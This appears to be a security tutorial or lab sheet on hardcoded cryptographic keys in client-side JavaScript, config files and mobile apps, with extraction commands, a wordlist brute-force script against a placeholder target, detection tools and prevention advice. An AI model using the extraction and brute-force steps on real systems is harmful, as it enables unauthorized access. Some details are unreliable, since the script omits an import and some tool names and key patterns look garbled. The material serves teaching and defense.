# Hardcoded Keys in Client-Side Code - Key Exposure Exploitation

## Overview

Hardcoding cryptographic keys in client-side code (JavaScript, mobile apps, configuration files) is a critical vulnerability. Attackers can easily extract these keys using browser dev tools, reverse engineering, or source code analysis, completely defeating the purpose of encryption.

## Why Hardcoding Keys is Critical

### The Problem
- Keys in client-side code are accessible to anyone with the application
- Browser dev tools (F12) expose JavaScript source
- Mobile apps can be decompiled/reverse engineered
- Configuration files can be extracted from GitHub, backups, etc.
- Keys provide complete access to encrypted data

### Impact
- Unauthorized data decryption
- Message forgery (if used for signing)
- Authentication bypass
- Privilege escalation
- Complete system compromise

## Common Hardcoding Patterns

### ❌ Pattern 1: Hardcoded in JavaScript
```javascript
const encryptionKey = "1234567890123456";
const apiKey = "sk_live_abc123xyz456";

function encryptData(data) {
    return AES.encrypt(data, encryptionKey);
}
```

**Vulnerability**: Visible in:
- Browser Developer Tools (F12)
- Page Source (Ctrl+U)
- Network requests (if sent to server)
- Cached browser files

### ❌ Pattern 2: Hardcoded in Configuration Files
```json
{
    "database": "...",
    "encryption_key": "my-secret-key-123",
    "api_token": "secret_token_here"
}
```

**Vulnerability**: Exposed in:
- Version control systems (.git)
- Backup files
- Server misconfiguration
- Environment variable dumps

### ❌ Pattern 3: Hardcoded in Mobile Apps
```java
public class SecurityConfig {
    private static final String API_KEY = "hardcoded_key_123";
    private static final String ENCRYPTION_KEY = "super_secret";
}
```

**Vulnerability**: Extracted by:
- APK decompilation
- Reverse engineering tools (IDA, Ghidra)
- String extraction
- Static analysis

## Exploitation Techniques

### 1. Browser Developer Tools Extraction
```bash
# Open F12 console and run:
Object.keys(window)  # Find global variables
JSON.stringify(window.CONFIG)  # Dump configuration objects
```

### 2. Source Code Analysis
```bash
# View page source
Ctrl+U or Right-click → View Page Source

# Search for common patterns
grep -r "key\|secret\|password" *.js
```

### 3. Network Request Interception
```bash
# Use Burp Suite, mitmproxy, or browser dev tools
# Capture requests and responses
# Extract keys from encrypted/decrypted data
```

### 4. Mobile App Decompilation
```bash
# Decompile APK
apktool d app.apk

# Decompile DEX
d2j-dex2jar app.dex

# Extract strings
strings app.apk | grep -i key
```

## Automated Exploitation

### Python Script to Brute-Force Encrypted Messages
```python
import requests
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# Configuration
url = "http://target.com/process"
encryption_key = b"hardcoded_key_123"  # Extracted from source

with open("wordlist.txt", "r") as f:
    words = f.readlines()

for word in words:
    word = word.strip()
    print(f"Trying: {word}")
    
    # Encrypt using extracted key
    iv = os.urandom(16)
    cipher = AES.new(encryption_key, AES.MODE_CBC, iv)
    ciphertext = cipher.encrypt(pad(word.encode(), 16))
    
    # Send to server
    payload = {
        "data": base64.b64encode(ciphertext).decode(),
        "iv": base64.b64encode(iv).decode()
    }
    response = requests.post(url, json=payload)
    
    if "success" in response.text:
        print(f"[+] Found: {word}")
        break
```

## Real-World Examples

### 1. Hardcoded AWS Keys
Developers accidentally commit AWS keys to GitHub repositories.
```bash
# Search for keys on GitHub
secrets-patterns pattern:"AKIA" repo:"*"
```

### 2. Firebase Database Keys
Google Firebase projects exposed due to hardcoded keys in Android apps.

### 3. Cryptocurrency Private Keys
Hardcoded private keys in smart contracts led to theft of millions.

### 4. Banking App Vulnerabilities
Mobile banking apps with hardcoded encryption keys compromised.

## Detection Methods

### 1. Code Review
```bash
# Search for common patterns
grep -r "secret\|key\|password" .
grep -r "sk_\|pk_" .  # AWS, Stripe patterns
```

### 2. Static Analysis Tools
```bash
# SAST tools detect hardcoded secrets
trustwavetools/secrets
truffleHog  # Scans for secrets in git history
bandit  # Python security linter
```

### 3. Binary Analysis
```bash
# Extract strings from compiled code
strings app.bin | grep -i secret
objdump -s app.o
```

## Prevention Strategies

### ✅ 1. Never Hardcode Secrets
Move all secrets to secure storage.

### ✅ 2. Environment Variables
```bash
# Load from environment
encryption_key = os.getenv('ENCRYPTION_KEY')
api_token = os.getenv('API_TOKEN')
```

### ✅ 3. Secure Key Management Services
- AWS Secrets Manager
- Azure Key Vault
- HashiCorp Vault
- Google Cloud KMS

### ✅ 4. Server-Side Encryption
Perform encryption on the server, not the client.

### ✅ 5. .gitignore for Secrets
```bash
# .gitignore
.env
.env.local
secrets.json
config.local.js
```

### ✅ 6. Secrets Scanning
```bash
# Pre-commit hook to prevent committing secrets
pip install detect-secrets
detect-secrets scan
```

## Secure Implementation

### ✅ Correct: Server-Side Encryption
```javascript
// Client sends plaintext to HTTPS server
fetch('/api/encrypt', {
    method: 'POST',
    body: JSON.stringify({ data: plaintext })
});

// Server encrypts and stores
const encrypted = cipher.encrypt(plaintext, serverKey);
```

### ✅ Correct: Environment Variables
```python
import os
from dotenv import load_dotenv

load_dotenv()
encryption_key = os.getenv('ENCRYPTION_KEY')
assert encryption_key, "ENCRYPTION_KEY not set"
```

### ✅ Correct: Secrets Manager
```python
import boto3

client = boto3.client('secretsmanager')
secret = client.get_secret_value(SecretId='my-secret')
encryption_key = secret['SecretString']
```

## Key Takeaways

✅ **Never hardcode keys in client-side code**  
✅ **Use environment variables or key management services**  
✅ **Perform encryption on the server side**  
✅ **Rotate keys regularly**  
✅ **Use .gitignore to prevent accidental commits**  
✅ **Implement secrets scanning in CI/CD**  
✅ **Audit code and binaries for hardcoded secrets**  

## References

- OWASP: Hardcoded Secrets
- CWE-798: Use of Hard-Coded Credentials
- NIST: Managing Secrets in Software

---

**Status**: Ready for exploitation  
**Difficulty**: Easy-Medium  
**Time to Complete**: 30-45 minutes
